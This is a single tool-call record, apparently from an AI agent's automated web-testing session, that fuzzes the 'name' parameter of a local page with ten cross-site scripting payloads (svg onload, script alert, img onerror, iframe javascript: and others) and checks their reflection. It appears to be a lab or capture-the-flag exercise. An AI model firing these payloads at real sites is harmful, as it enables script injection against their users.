# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"批量探测过滤边界：多种标签/事件/大小写写法，比较回显差异","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"fuzztag":true,"max-requests":10,"packet":"GET /page?name={{urlescape({{params(p)}})}} HTTP/1.1\r\nHost: 127.0.0.1:33078\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n","regexp-match":"value=\"[^\"]*\"?\u003c/?[^\\n]{0,60}","timeout":10,"variables":{"p":["\"\u003e\u003csvg/onload=alert(1)\u003e","\"\u003e\u003cscript\u003ealert(1)\u003c/script\u003e","\"\u003e\u003cimg src=x onerror=alert(1)\u003e","\" onmouseover=\"alert(1)","\"\u003e\u003csvg/onload=alert`1`\u003e","\"\u003e\u003csvg/onload=confirm(1)\u003e","\"\u003e\u003csvg/OnLoad=alert(1)\u003e","'\u003e\u003csvg/onload=alert(1)\u003e","\"\u003e\u003ciframe src=javascript:alert(1)\u003e","\"\u003e\u003cdetails open ontoggle=alert(1)\u003e"]}},"identifier":"probe_filter_boundary"}
```

